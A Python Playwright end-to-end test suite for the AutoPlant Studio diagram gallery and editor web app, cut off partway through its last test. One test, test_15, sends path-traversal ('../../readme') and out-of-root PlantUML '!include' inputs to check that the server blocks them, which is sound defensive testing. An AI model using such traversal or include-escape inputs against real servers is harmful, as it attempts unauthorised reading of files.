"""
AutoPlant Studio — Automated Playwright E2E, Human-Task & WCAG 2.1 AA Regression Suite

Run via:
    pytest tests/test_studio_e2e.py -v
or directly:
    python tests/test_studio_e2e.py
"""

import socket
import sys
import threading
import time
from pathlib import Path
from typing import Generator

import pytest
import uvicorn
from playwright.sync_api import Browser, Page, Playwright, sync_playwright

ROOT_DIR = Path(__file__).resolve().parent.parent
if str(ROOT_DIR) not in sys.path:
    sys.path.insert(0, str(ROOT_DIR))

from web.server import create_app  # noqa: E402


def _find_free_port() -> int:
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        s.bind(("127.0.0.1", 0))
        return int(s.getsockname()[1])


@pytest.fixture(scope="module")
def live_server_url() -> Generator[str, None, None]:
    port = _find_free_port()
    app = create_app()
    config = uvicorn.Config(app, host="127.0.0.1", port=port, log_level="warning")
    server = uvicorn.Server(config)
    thread = threading.Thread(target=server.run, daemon=True)
    thread.start()

    deadline = time.time() + 15.0
    while time.time() < deadline:
        try:
            with socket.create_connection(("127.0.0.1", port), timeout=0.5):
                break
        except OSError:
            time.sleep(0.1)
    else:
        raise RuntimeError("Failed to start ephemeral AutoPlant Studio test server")

    # Pre-warm the persistent JVM pipe pool once so individual clone/render tests never hit cold-JVM boot timeouts
    from config.settings import Settings
    from utils.plantuml_pipe import get_plantuml_pipe_pool

    _s = Settings()
    get_plantuml_pipe_pool(Path(_s.PLANTUML_JAR), _s.BASE_DIR).render_svg(
        "@startuml\nAlice -> Bob: warm\n@enduml", include_dir=_s.BASE_DIR
    )

    yield f"http://127.0.0.1:{port}"
    server.should_exit = True
    thread.join(timeout=5.0)


@pytest.fixture(scope="module")
def playwright_instance() -> Generator[Playwright, None, None]:
    with sync_playwright() as pw:
        yield pw


@pytest.fixture(scope="module")
def browser_instance(playwright_instance: Playwright) -> Generator[Browser, None, None]:
    browser = playwright_instance.chromium.launch(
        headless=True,
        args=[
            "--disable-backgrounding-occluded-windows",
            "--disable-renderer-backgrounding",
            "--disable-background-timer-throttling",
        ],
    )
    yield browser
    browser.close()


@pytest.fixture()
def page(browser_instance: Browser, live_server_url: str) -> Generator[Page, None, None]:
    context = browser_instance.new_context(viewport={"width": 1440, "height": 900})
    pg = context.new_page()
    errors: list[str] = []
    pg.on("pageerror", lambda exc: errors.append(str(exc)))
    pg.goto(live_server_url, wait_until="networkidle")
    pg.wait_for_selector("#assetGrid .asset-card", timeout=10000)
    yield pg
    assert errors == [], f"Unexpected browser page errors: {errors}"
    context.close()


def _select_studio_asset(pg: Page, label_substr: str) -> None:
    pg.click("#btnStudioSwitcher")
    pg.wait_for_selector("#studioSwitcherPopover.open")
    pg.locator(f'#studioFilmstrip .strip-thumb[aria-label*="{label_substr}"]').first.click()


def test_01_gallery_ia_and_build_panel_scope(page: Page) -> None:
    """Verify two-tab IA, spacious 2-column gallery default + untruncated list view, and pure batch build scope."""
    tabs = page.locator(".main-nav .nav-tab")
    assert tabs.count() == 2
    assert "图库" in tabs.nth(0).inner_text()
    assert "编辑台" in tabs.nth(1).inner_text()

    assert page.evaluate("getComputedStyle(document.getElementById('compareModal')).visibility") == "hidden"
    assert page.locator("#buildPanel").is_hidden()

    # Default gallery renders high-density 4-column cards on 1440px viewport (4 cards aligned per row)
    cards = page.locator("#assetGrid .asset-card")
    assert cards.count() == 23
    row1_boxes = [cards.nth(i).bounding_box() for i in range(4)]
    assert all(b is not None and 280 <= b["width"] <= 380 for b in row1_boxes)
    assert len({round(b["y"]) for b in row1_boxes if b is not None}) == 1
    row2_first = cards.nth(4).bounding_box()
    assert row2_first is not None and row1_boxes[0] is not None and row2_first["y"] > row1_boxes[0]["y"] + 160

    # Full-width list view shows all 23 titles cleanly without cramped split-pane squeeze
    page.click("#optLayoutTable")
    assert page.locator("#assetTableBody tr").count() == 23
    page.click("#optLayoutGrid")

    # Pure batch-scope checkbox lives in the build panel and does NOT mutate the library
    page.click("#btnOpenBuild")
    page.wait_for_function("document.getElementById('buildPanel').classList.contains('open')")
    seq_chk = page.locator('#sidebarDirList .dir-row[aria-label*="data/sequences"]')
    seq_chk.click()
    assert page.locator("#assetGrid .asset-card").count() == 23
    assert "构建所选 (20)" in page.locator("#btnRunBatchLabel").inner_text()
    seq_chk.click()
    assert "批量构建 (23)" in page.locator("#btnRunBatchLabel").inner_text()
    page.keyboard.press("Escape")
    page.wait_for_function("!document.getElementById('buildPanel').classList.contains('open')")


def test_02_zero_result_empty_state_and_focus_recovery(page: Page) -> None:
    """Verify contextual empty state and one-click filter reset in both Gallery and List layouts."""
    page.fill("#searchInput", "zzzz_not_found_404")
    assert page.locator("#emptyState").is_visible()
    assert "zzzz_not_found_404" in page.locator("#emptyStateDesc").inner_text()
    assert page.locator("#libWorkspace").is_hidden()

    page.click("#optLayoutTable")
    assert page.locator("#emptyState").is_visible()

    page.click("#btnClearFilters")
    assert page.locator("#emptyState").is_hidden()
    assert page.locator("#assetTableBody tr").count() == 23
    focused_id = page.evaluate("document.activeElement && document.activeElement.id")
    assert focused_id == "searchInput"
    page.click("#optLayoutGrid")


def test_03_cross_session_localstorage_draft_inline_diff_and_revert(page: Page) -> None:
    """Verify localStorage cross-session draft persistence, LCS inline Diff view, and clean Revert."""
    page.click("#navViewStudio")
    page.wait_for_function("document.getElementById('codeRawTextarea').value.length > 20")

    original_yaml = page.input_value("#codeRawTextarea")
    mutated_yaml = original_yaml.replace('version: "1.0.0"', 'version: "2.6.0-draft"\n# draft-note', 1)
    page.fill("#codeRawTextarea", mutated_yaml)

    stored = page.evaluate("localStorage.getItem('autoplant_drafts_v1')")
    assert stored is not None and "2.6.0-draft" in stored

    page.reload(wait_until="networkidle")
    page.click("#navViewStudio")
    page.wait_for_function("document.getElementById('codeRawTextarea').value.includes('2.6.0-draft')")
    assert page.input_value("#codeRawTextarea") == mutated_yaml
    assert page.locator("#btnToggleDiff").is_visible()
    assert page.locator("#btnRevertCode").is_visible()

    page.click("#btnToggleDiff")
    assert page.locator("#diffStage").is_visible()
    stats_text = page.locator("#diffSummaryStats").inner_text()
    assert "+2 新增 / -1 删除" in stats_text
    assert page.locator("#diffBody .diff-row.add").count() == 2
    assert page.locator("#diffBody .diff-row.del").count() == 1

    page.click("#btnRevertCode")
    assert page.locator("#diffStage").is_hidden()
    assert page.input_value("#codeRawTextarea") == original_yaml
    assert page.evaluate("localStorage.getItem('autoplant_drafts_v1')") is None


def test_04_error_line_gutter_highlight_and_bidirectional_jump(page: Page) -> None:
    """Verify YAML and PlantUML exact error line gutter highlight and click-to-jump."""
    page.click("#navViewStudio")
    page.wait_for_function("document.getElementById('codeRawTextarea').value.length > 20")

    orig = page.input_value("#codeRawTextarea")
    lines = orig.split("\n")
    broken_yaml = "\n".join([lines[0], lines[1], "broken_flow: [unclosed", *lines[2:]])
    page.fill("#codeRawTextarea", broken_yaml)
    page.evaluate("const t = document.getElementById('codeRawTextarea'); t.setSelectionRange(0, 0);")
    page.click("#btnValidateCode")
    page.wait_for_selector("#diagBar.error", timeout=10000)

    err_gutter = page.locator("#codeGutter .gutter-ln.err")
    assert err_gutter.count() == 1
    err_ln = int(err_gutter.get_attribute("data-ln") or "0")
    assert err_ln >= 3
    assert page.locator("#codeHighlightPre mark.line-err-mark").count() == 1
    assert page.locator("#btnDiagJump").is_visible()

    page.click("#btnDiagJump")
    cursor_label = page.locator("#edCursorText").inner_text()
    assert f"Ln {err_ln}," in cursor_label
    assert page.evaluate("document.activeElement && document.activeElement.id") == "codeRawTextarea"

    page.click("#btnRevertCode")

    page.click("#tabPuml")
    puml_orig = page.input_value("#codeRawTextarea")
    puml_lines = puml_orig.split("\n")
    broken_puml = "\n".join([*puml_lines[:4], "INVALID_PUML_TOKEN_XYZ ???", *puml_lines[4:]])
    page.fill("#codeRawTextarea", broken_puml)
    page.evaluate("const t = document.getElementById('codeRawTextarea'); t.setSelectionRange(0, 0);")
    page.click("#btnValidateCode")
    page.wait_for_selector("#diagBar.error", timeout=15000)

    puml_err_gutter = page.locator("#codeGutter .gutter-ln.err")
    assert puml_err_gutter.count() == 1
    assert int(puml_err_gutter.get_attribute("data-ln") or "0") == 5
    page.click("#diagBar")
    assert "Ln 5," in page.locator("#edCursorText").inner_text()

    page.click("#btnRevertCode")


def test_05_heterogeneous_assets_jsonl_and_json_tree(page: Page) -> None:
    """Verify collision-free JSONL syntax highlighting, truthful single-canvas mode, and json_yaml precheck."""
    page.click("#navViewStudio")
    _select_studio_asset(page, "(wbs_source_data)")
    page.wait_for_function("document.getElementById('edPathText').textContent.includes('wbs_source_data.puml')")

    assert page.locator("#stModeDual").is_disabled()
    assert "active" in (page.locator("#stModeSingle").get_attribute("class") or "")

    page.click("#tabYaml")
    assert "wbs_source_data.jsonl" in page.locator("#edPathText").inner_text()
    assert page.locator("#edReadonlyBadge").is_visible()
    assert page.locator("#btnSaveRender").is_disabled()
    pre_text = page.locator("#codeHighlightPre").inner_text()
    assert 'class="tok-' not in pre_text

    _select_studio_asset(page, "json_simple")
    page.wait_for_function("document.getElementById('edPathText').textContent.includes('data/json/json.yaml')")
    page.click("#btnValidateCode")
    page.wait_for_function("document.getElementById('diagText').textContent.includes('预检全部通过')", timeout=15000)


def test_06_modal_validation_focus_trap_and_hidden_leak_guard(page: Page) -> None:
    """Verify closed modals are visibility:hidden (0 focus leak), focus traps work, and Create modal validates inline."""
    vis_states = page.evaluate(
        "['cmdModal','qlModal','createModal','compareModal'].map(id => getComputedStyle(document.getElementById(id)).visibility)"
    )
    assert vis_states == ["hidden", "hidden", "hidden", "hidden"]

    page.click("#btnOpenCmd")
    page.wait_for_selector("#cmdModal.open")
    for _ in range(5):
        page.keyboard.press("Tab")
        inside = page.evaluate("Boolean(document.activeElement.closest('#cmdModal'))")
        assert inside is True
    page.keyboard.press("Escape")
    assert page.evaluate("document.activeElement && document.activeElement.id") == "btnOpenCmd"

    page.click("#btnOpenCreate")
    page.wait_for_selector("#createModal.open")
    assert page.get_attribute("#newFmtPuml", "aria-pressed") == "true"
    page.fill("#newYaml", "@startuml\nINVALID_PUML_SYNTAX_TOKEN ???\n@enduml")
    page.click("#btnValidateCreate")
    page.wait_for_function(
        "document.getElementById('createErrorBox').getAttribute('role') === 'alert'",
        timeout=15000,
    )
    page.click("#newFmtYaml")
    assert page.get_attribute("#newFmtYaml", "aria-pressed") == "true"
    page.fill("#newYaml", "id: km_broken\ntitle: Missing Type\n")
    page.click("#btnValidateCreate")
    page.wait_for_function(
        "document.getElementById('createErrorBox').textContent.includes('diagram_type')",
        timeout=10000,
    )
    assert "diagram_type" in page.locator("#createErrorBox").inner_text()
    page.click("#btnCancelCreate")
    assert page.evaluate("document.activeElement && document.activeElement.id") == "btnOpenCreate"


def test_07_wcag_aa_contrast_and_dark_mode_parity(page: Page) -> None:
    """Programmatically verify WCAG 2.1 AA >= 4.5:1 contrast across Light & Dark tokens (including primary CTA) and dark SVG previews."""
    contrast_js = """
    () => {
      function parseHex(h) {
        h = h.trim().replace('#', '');
        if (h.length === 3) h = h.split('').map(c => c + c).join('');
        return [parseInt(h.slice(0,2),16), parseInt(h.slice(2,4),16), parseInt(h.slice(4,6),16)];
      }
      function lum([r,g,b]) {
        const a = [r,g,b].map(v => {
          v /= 255;
          return v <= 0.03928 ? v / 12.92 : Math.pow((v + 0.055) / 1.055, 2.4);
        });
        return 0.2126 * a[0] + 0.7152 * a[1] + 0.0722 * a[2];
      }
      function cr(fg, bg) {
        const l1 = lum(parseHex(fg)), l2 = lum(parseHex(bg));
        return (Math.max(l1, l2) + 0.05) / (Math.min(l1, l2) + 0.05);
      }
      const cs = getComputedStyle(document.documentElement);
      const bgApp = cs.getPropertyValue('--bg-app');
      const bgSurf = cs.getPropertyValue('--bg-surface');
      const bgSub = cs.getPropertyValue('--bg-subtle');
      return {
        secondary_on_surf: cr(cs.getPropertyValue('--fg-secondary'), bgSurf),
        muted_on_sub: cr(cs.getPropertyValue('--fg-muted'), bgSub),
        subtle_on_app: cr(cs.getPropertyValue('--fg-subtle'), bgApp),
        subtle_on_sub: cr(cs.getPropertyValue('--fg-subtle'), bgSub),
        cta_fg_on_bg: cr(cs.getPropertyValue('--btn-primary-fg'), cs.getPropertyValue('--btn-primary-bg')),
      };
    }
    """
    light_ratios = page.evaluate(contrast_js)
    for name, ratio in light_ratios.items():
        assert ratio >= 4.5, f"Light mode contrast failed WCAG AA for {name}: {ratio:.2f}"

    page.click("#btnToggleTheme")
    # Verify atomic 0ms theme switch on persistent masthead buttons (zero dark-on-dark transition lag)
    wordmark_rgb = page.evaluate("getComputedStyle(document.getElementById('brandHomeBtn')).color")
    assert wordmark_rgb == "rgb(244, 241, 235)", f"Expected instant dark-mode foreground rgb(244, 241, 235), got {wordmark_rgb}"
    dark_ratios = page.evaluate(contrast_js)
    for name, ratio in dark_ratios.items():
        assert ratio >= 4.5, f"Dark mode contrast failed WCAG AA for {name}: {ratio:.2f}"

    ebnf_src = page.locator('.asset-card img[alt*="EBNF"]').get_attribute("src") or ""
    assert "tech_slate.svg" in ebnf_src
    page.click("#btnToggleTheme")


def test_08_mobile_viewport_build_panel_and_directory_purity(page: Page) -> None:
    """Verify 390x844 zero horizontal overflow, build sheet fits viewport, and strict data/ vs output/ purity."""
    page.set_viewport_size({"width": 390, "height": 844})
    assert page.evaluate("document.documentElement.scrollWidth") <= 390
    assert page.locator("#assetGrid").bounding_box()["width"] <= 390

    page.click("#btnOpenBuild")
    page.wait_for_function("document.getElementById('buildPanel').classList.contains('open')")
    panel = page.locator("#buildPanel").bounding_box()
    assert panel is not None and panel["x"] >= 0 and panel["x"] + panel["width"] <= 390
    page.keyboard.press("Escape")
    page.wait_for_function("!document.getElementById('buildPanel').classList.contains('open')")

    non_svg_in_out = [p for p in (ROOT_DIR / "output").rglob("*") if p.is_file() and p.suffix.lower() != ".svg"]
    media_in_data = [
        p for p in (ROOT_DIR / "data").rglob("*") if p.is_file() and p.suffix.lower() in {".svg", ".png", ".jpg", ".jpeg", ".zip"}
    ]
    assert non_svg_in_out == [], f"Non-SVG files found in output/: {non_svg_in_out}"
    assert media_in_data == [], f"Image/archive files found in data/: {media_in_data}"


def test_09_per_hunk_revert_in_diff_view(page: Page) -> None:
    """Edit two distant regions, then revert only one hunk and keep the other draft change."""
    page.click("#navViewStudio")
    page.wait_for_function("document.getElementById('codeRawTextarea').value.length > 20")
    original = page.input_value("#codeRawTextarea")
    lines = original.split("\n")
    assert len(lines) > 30
    lines[1] = lines[1] + " # HUNK_A"
    lines[25] = lines[25] + " # HUNK_B"
    page.fill("#codeRawTextarea", "\n".join(lines))

    page.click("#btnToggleDiff")
    assert page.locator("#diffBody .diff-hunk-revert").count() == 2
    assert "2 处变更" in page.locator("#diffSummaryStats").inner_text()

    page.locator("#diffBody .diff-hunk-revert").first.click()
    after = page.input_value("#codeRawTextarea")
    assert "HUNK_A" not in after
    assert "HUNK_B" in after
    assert page.locator("#diffBody .diff-hunk-revert").count() == 1

    page.locator("#diffBody .diff-hunk-revert").first.click()
    assert page.input_value("#codeRawTextarea") == original
    assert page.locator("#btnRevertCode").is_hidden()
    assert page.evaluate("localStorage.getItem('autoplant_drafts_v1')") is None


def test_10_multi_tab_draft_conflict_detection_and_merge_write(page: Page, live_server_url: str) -> None:
    """Two tabs share localStorage: other-asset drafts must survive, same-asset edits must raise a conflict."""
    page.click("#navViewStudio")
    page.wait_for_function("document.getElementById('codeRawTextarea').value.length > 20")
    base = page.input_value("#codeRawTextarea")
    page.fill("#codeRawTextarea", base + "\n# from_tab_A")

    tab_b = page.context.new_page()
    tab_b.goto(live_server_url, wait_until="networkidle")
    tab_b.wait_for_selector("#assetGrid .asset-card")

    tab_b.click("#navViewStudio")
    _select_studio_asset(tab_b, "(km_ddd_knowledge_mesh)")
    tab_b.wait_for_function("document.getElementById('edPathText').textContent.includes('ddd')")
    other = tab_b.input_value("#codeRawTextarea")
    tab_b.fill("#codeRawTextarea", other + "\n# from_tab_B_other_asset")
    stored = page.evaluate("localStorage.getItem('autoplant_drafts_v1')")
    assert "from_tab_A" in stored and "from_tab_B_other_asset" in stored

    _select_studio_asset(tab_b, "(km_zerotrust_rag)")
    tab_b.wait_for_function("document.getElementById('codeRawTextarea').value.includes('from_tab_A')")
    tab_b.fill("#codeRawTextarea", base + "\n# from_tab_B_same_asset")

    page.wait_for_selector("#conflictActions:not(.hidden)", timeout=10000)
    assert "CONFLICT" in page.locator("#diagMeta").inner_text()

    page.click("#btnConflictTheirs")
    assert "from_tab_B_same_asset" in page.input_value("#codeRawTextarea")
    assert page.locator("#conflictActions").is_hidden()

    page.click("#btnRevertCode")
    tab_b.click("#btnRevertCode")
    _select_studio_asset(tab_b, "(km_ddd_knowledge_mesh)")
    tab_b.wait_for_function("document.getElementById('codeRawTextarea').value.includes('from_tab_B_other_asset')")
    tab_b.click("#btnRevertCode")
    tab_b.close()
    page.wait_for_function("localStorage.getItem('autoplant_drafts_v1') === null")


def test_11_compare_dialog_opens_from_gallery_and_closes_with_escape(page: Page) -> None:
    """The light/dark compare lives in its own dialog: opens from gallery card, slider is keyboard operable."""
    first_card = page.locator("#assetGrid .asset-card").first
    first_card.hover()
    first_card.locator("[data-pin]").click()
    page.wait_for_selector("#compareModal.open")
    assert page.locator("#cwStage").is_visible()
    before = int(page.get_attribute("#cwStage", "aria-valuenow") or "0")
    page.focus("#cwStage")
    page.keyboard.press("ArrowRight")
    after = int(page.get_attribute("#cwStage", "aria-valuenow") or "0")
    assert after == before + 5
    assert f"{after}%" in page.locator("#cwReadout").inner_text()
    page.keyboard.press("Escape")
    page.wait_for_function("!document.getElementById('compareModal').classList.contains('open')")


def test_12_exhibition_ergonomics_zoom_active_line_and_scroll_memory(page: Page) -> None:
    """Verify slash-to-search, metrics, active-line editor highlight, keyboard split sash, and scroll memory."""
    assert page.locator("#statTotalPlates").inner_text().strip() == "23"
    assert page.locator("#statDualPlates").inner_text().strip() == "12"

    page.keyboard.press("/")
    assert page.evaluate("document.activeElement && document.activeElement.id") == "searchInput"
    page.keyboard.press("Tab")

    page.evaluate("document.getElementById('libResultsPane').scrollTop = 260")
    scrolled = page.evaluate("document.getElementById('libResultsPane').scrollTop")
    assert scrolled >= 200

    page.click("#navViewStudio")
    page.wait_for_function("document.getElementById('codeRawTextarea').value.length > 20")

    page.click("#codeRawTextarea")
    assert page.locator("#codeGutter .gutter-ln.cur").count() == 1

    before_w = page.locator(".editor-column").bounding_box()["width"]
    page.focus("#splitSash")
    page.keyboard.press("ArrowRight")
    after_w = page.locator(".editor-column").bounding_box()["width"]
    assert after_w > before_w

    page.locator("#pzPrimary").hover()
    page.mouse.wheel(0, -160)
    assert page.locator("#stZoomPct").inner_text() != "100%"
    page.locator("#pzPrimary").dblclick()
    assert page.locator("#stZoomPct").inner_text() == "100%"

    page.click("#btnStudioBack")
    page.wait_for_function("document.getElementById('libResultsPane').scrollTop >= 200")


def test_13_folio_v_exhibition_craft_and_svg_artwork_integrity(page: Page) -> None:
    """Verify multi-token search + highlight, modality select, keyboard retrieval -> readable lightbox (185%), theme flip, and dark SVG integrity."""
    page.fill("#searchInput", "rag comp")
    assert page.locator("#assetGrid .asset-card").count() == 1
    assert page.locator("#assetGrid mark.kw-hit").count() >= 2
    assert "1/23" in page.locator("#crumbCount").inner_text()
    assert page.locator("#btnQuickResetFacets").is_visible()

    page.focus("#searchInput")
    page.keyboard.press("Enter")
    page.wait_for_selector("#qlModal.open")
    page.click("#qlZoomReadable")
    assert page.locator("#qlZoomText").inner_text().strip() == "185%"
    page.click("#qlZoomReadable")
    assert page.locator("#qlZoomText").inner_text().strip() == "100%"
    page.keyboard.press("Escape")
    page.wait_for_function("!document.getElementById('qlModal').classList.contains('open')")

    page.click("#btnQuickResetFacets")
    assert page.locator("#assetGrid .asset-card").count() == 23
    page.select_option("#modalitySelect", "SEQUENCE")
    assert page.locator("#assetGrid .asset-card").count() == 4
    page.click("#fltDualOnly")
    assert page.locator("#assetGrid .asset-card").count() == 1
    page.click("#btnQuickResetFacets")
    assert page.locator("#assetGrid .asset-card").count() == 23

    # Card in-place theme flip syncs straight into Fullscreen Lightbox (default classic_ivory / templates/style.puml)
    card = page.locator("#assetGrid .asset-card").first
    src_before = card.locator("img").get_attribute("src") or ""
    assert "km_ddd_knowledge_mesh.svg" in src_before and "tech_slate" not in src_before
    assert card.locator(".ac-canvas.ivory").count() == 1
    card.hover()
    card.locator("[data-flip-plate]").click()
    card = page.locator("#assetGrid .asset-card").first
    src_after = card.locator("img").get_attribute("src") or ""
    assert "tech_slate.svg" in src_after

    card.locator(".ac-canvas").click()
    page.wait_for_selector("#qlModal.open")
    assert "tech_slate.svg" in (page.locator("#qlImg").get_attribute("src") or "")
    page.click("#qlFlipBg")
    ql_flipped_src = page.locator("#qlImg").get_attribute("src") or ""
    assert "km_ddd_knowledge_mesh.svg" in ql_flipped_src and "tech_slate" not in ql_flipped_src
    idx_before = int(page.locator("#qlIndexText").inner_text().split("/")[0])
    assert page.locator("#qlIndexText").inner_text().endswith("/23")
    page.keyboard.press("ArrowRight")
    idx_after = int(page.locator("#qlIndexText").inner_text().split("/")[0])
    assert idx_after == idx_before % 23 + 1
    page.keyboard.press("Escape")
    page.wait_for_function("!document.getElementById('qlModal').classList.contains('open')")

    # Studio single-canvas default + stacked/dual modes + direct bridge to Split-Curtain Compare
    page.click("#navViewStudio")
    page.wait_for_function("document.getElementById('codeRawTextarea').value.length > 20")
    assert "single" in (page.locator("#stageBoards").get_attribute("class") or "")
    page.click("#stModeStack")
    assert "stack" in (page.locator("#stageBoards").get_attribute("class") or "")
    page.click("#stOpenCompare")
    page.wait_for_selector("#compareModal.open")
    assert page.locator("#cwReadout").inner_text().strip() == "50%"
    page.keyboard.press("Escape")
    page.wait_for_function("!document.getElementById('compareModal').classList.contains('open')")

    dark_svgs = sorted((ROOT_DIR / "output" / "models" / "themes").glob("*.tech_slate.svg"))
    assert len(dark_svgs) == 12
    for svg_file in dark_svgs:
        raw = svg_file.read_text(encoding="utf-8")
        assert "#F1F1F1" not in raw and "#FFFFFF" not in raw, f"Unstyled white fill in {svg_file.name}"
        assert "v$version" not in raw, f"Unexpanded macro in {svg_file.name}"


def test_14_optimizations_templates_toolbar_wrap_table_and_a11y(page: Page) -> None:
    """Verify 12 starter templates, non-destructive Create form sync, 23-plate Command Palette, 1118px zero-clipping, single-canvas flip, and ARIA states."""
    assert page.get_attribute("#optLayoutGrid", "aria-pressed") == "true"
    assert page.get_attribute("#optLayoutTable", "aria-pressed") == "false"
    page.fill("#searchInput", "rag")
    assert page.locator("#btnClearSearch").is_visible()
    page.click("#btnClearSearch")
    assert page.input_value("#searchInput") == ""
    assert page.locator("#btnClearSearch").is_hidden()

    page.click("#btnOpenCmd")
    page.wait_for_selector("#cmdModal.open")
    assert page.locator("#cmdList .cmd-item").count() == 9 + 23
    page.click("#btnCmdClose")
    page.wait_for_function("!document.getElementById('cmdModal').classList.contains('open')")

    page.click("#btnOpenCreate")
    page.wait_for_selector("#createModal.open")
    assert page.locator("#newType option").count() == 12
    assert page.get_attribute("#newFmtPuml", "aria-pressed") == "true"
    assert page.input_value("#newTheme") == "classic_ivory"
    page.select_option("#newType", "activity")
    puml_before = page.input_value("#newYaml")
    assert "!include templates/style.puml" in puml_before and "@startuml" in puml_before
    page.fill("#newYaml", puml_before + "\n' USER_CUSTOM_PUML_KEEP")
    page.fill("#newSlug", "audit_gate")
    page.fill("#newTitle", "DiagramLoop｜质量门禁实测")
    puml_patched = page.input_value("#newYaml")
    assert '"km_audit_gate"' in puml_patched
    assert "title DiagramLoop｜质量门禁实测" in puml_patched
    assert "' USER_CUSTOM_PUML_KEEP" in puml_patched

    page.click("#newFmtYaml")
    assert page.get_attribute("#newFmtYaml", "aria-pressed") == "true"
    yaml_before = page.input_value("#newYaml")
    assert "type: decision" in yaml_before
    page.fill("#newYaml", yaml_before + "\n# USER_CUSTOM_BODY_KEEP")
    page.fill("#newSlug", "audit_gate_yaml")
    yaml_patched = page.input_value("#newYaml")
    assert "id: km_audit_gate_yaml" in yaml_patched
    assert "title: DiagramLoop｜质量门禁实测" in yaml_patched
    assert "# USER_CUSTOM_BODY_KEEP" in yaml_patched
    page.click("#btnCancelCreate")

    page.set_viewport_size({"width": 1118, "height": 860})
    page.click("#optLayoutTable")
    act_cell_overflow = page.evaluate(
        "Array.from(document.querySelectorAll('#assetTableBody td.col-act')).some(td => td.scrollWidth > td.clientWidth + 1)"
    )
    assert act_cell_overflow is False

    page.click("#navViewStudio")
    page.wait_for_function("document.getElementById('codeRawTextarea').value.length > 20")
    dl_box = page.locator("#stDownloadSvg").bounding_box()
    tb_box = page.locator(".canvas-toolbar").bounding_box()
    assert dl_box is not None and tb_box is not None
    assert dl_box["x"] + dl_box["width"] <= tb_box["x"] + tb_box["width"] + 1

    assert page.get_attribute("#stModeSingle", "aria-pressed") == "true"
    assert page.locator("#stSingleFlipTheme").is_visible()
    src_1 = page.locator("#imgBoardPrimary").get_attribute("src") or ""
    page.click("#stSingleFlipTheme")
    src_2 = page.locator("#imgBoardPrimary").get_attribute("src") or ""
    assert src_1 != src_2


def test_15_security_boundary_deeplink_clone_delete_and_warm_pipe(page: Page, live_server_url: str) -> None:
    """Verify path-traversal/include security blocks, warm JVM pipe speed, URL hash deep-link reload, derived PUML notice, and model clone + two-step delete cleanup."""
    trav_status = page.evaluate(
        "async () => (await fetch('/api/source?category=wbs&id=../../readme')).status"
    )
    assert trav_status == 400

    sec_res = page.evaluate(
        """async () => {
          const r = await fetch('/api/validate', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ kind: 'puml', content: '@startuml\\n!include C:/outside_root_escape/templates/secret.puml\\nAlice -> Bob: hi\\n@enduml' })
          });
          return await r.json();
        }"""
    )
    assert sec_res["valid"] is False and sec_res["security_ok"] is False

    _warmup = page.evaluate(
        "async () => (await fetch('/api/validate', { method: 'POST', headers: {'Content-Type':'application/json'}, body: JSON.stringify({kind:'puml', content:'@startuml\\nAlice -> Bob: warm\\n@enduml'}) })).json()"
    )
    warm_res = page.evaluate(
        "async () => (await fetch('/api/validate', { method: 'POST', headers: {'Content-Type':'application/json'}, body: JSON.stringify({kind:'puml', content:'@startuml\\nAlice -> Bob: fast\\n@enduml'}) })).json()"
    )
    assert warm_res["valid"] is True
    assert warm_res["elapsed_ms"] < 350, f"Expected warm pipe < 350ms, got {warm_res['elapsed_ms']}ms"

    page.goto(f"{live_server_url}/#studio/models%3Akm_ddd_knowledge_mesh", wait_until="networkidle")
    page.wait_for_function("document.getElementById('edPathText').textContent.includes('class_ddd_knowledge_mesh.yaml')")
    assert page.locator("#paneStudio").is_visible()
    page.reload(wait_until="networkidle")
    page.wait_for_function("document.getElementById('edPathText').textContent.includes('class_ddd_knowledge_mesh.yaml')")
    assert page.locator("#paneStudio").is_visible()

    assert page.locator("#derivedPumlNotice").is_hidden()
    page.click("#tabPuml")
    assert page.locator("#derivedPumlNotice").is_hidden()
    assert page.evaluate("document.getElementById('codeRawTextarea').readOnly") is False
    page.click("#tabYaml")
    assert page.locator("#derivedPumlNotice").is_hidden()

    page.click("#btnStudioClone")
    page.wait_for_function("document.getElementById('sbCountAll').textContent.trim() === '24'", timeout=45000)
    assert "_copy" in page.locator("#edPathText").inner_text()

    page.click("#btnStudioDelete")
    assert "确认删除" in page.locator("#btnStudioDelete").inner_text()
    page.click("#btnStudioDelete")
    page.wait_for_function("document.getElementById('sbCountAll').textContent.trim() === '23'", timeout=30000)

    orphan_copies = list((ROOT_DIR / "data" / "models").glob("*_copy*.yaml")) + list(
        (ROOT_DIR / "output" / "models").glob("*_copy*.svg")
    )
    assert orphan_copies == [], f"Found leftover cloned files after delete: {orphan_copies}"


def test_16_recursive_micro_craft_alignment_scrollbars_and_theme_parity(page: Page) -> None:
    """Verify pixel-exact 28px optical rails, integer 20px editor rhythm, popover/drawer mutual exclusion, cmd scrollIntoView, and mobile Create CTA visibility."""
    lib_metrics = page.evaluate(
        """() => {
          const dualChipH = Math.round(document.getElementById('fltDualOnly').getBoundingClientRect().height);
          const modH = Math.round(document.getElementById('modalitySelect').getBoundingClientRect().height);
          const segH = Math.round(document.querySelector('.lib-tools .seg-group').getBoundingClientRect().height);
          return { dualChipH, modH, segH };
        }"""
    )
    assert lib_metrics["dualChipH"] == 28 and lib_metrics["modH"] == 28 and lib_metrics["segH"] == 28

    page.click("#btnOpenBuild")
    page.wait_for_function("document.getElementById('buildPanel').classList.contains('open')")
    bp_box = page.locator("#buildPanel").bounding_box()
    assert bp_box is not None and bp_box["y"] >= 56
    page.click("#btnToggleTerminal")
    assert not page.evaluate("document.getElementById('buildPanel').classList.contains('open')")
    assert page.locator("#terminalDrawer").is_visible()
    page.click("#btnCloseTerm")

    page.click("#btnOpenCmd")
    page.wait_for_selector("#cmdModal.open")
    for _ in range(25):
        page.keyboard.press("ArrowDown")
    cmd_in_view = page.evaluate(
        """() => {
          const list = document.getElementById('cmdList');
          const act = list.querySelector('.cmd-item.active');
          const lr = list.getBoundingClientRect();
          const ar = act.getBoundingClientRect();
          return ar.top >= lr.top - 1 && ar.bottom <= lr.bottom + 1;
        }"""
    )
    assert cmd_in_view is True
    page.keyboard.press("Escape")

    page.click("#navViewStudio")
    page.wait_for_function("document.getElementById('codeRawTextarea').value.length > 20")
    studio_metrics = page.evaluate(
        """() => {
          const edSegH = Math.round(document.querySelector('.editor-header .seg-group').getBoundingClientRect().height);
          const edBtnH = Math.round(document.getElementById('btnValidateCode').getBoundingClientRect().height);
          const cvSegH = Math.round(document.querySelector('.canvas-toolbar .seg-group').getBoundingClientRect().height);
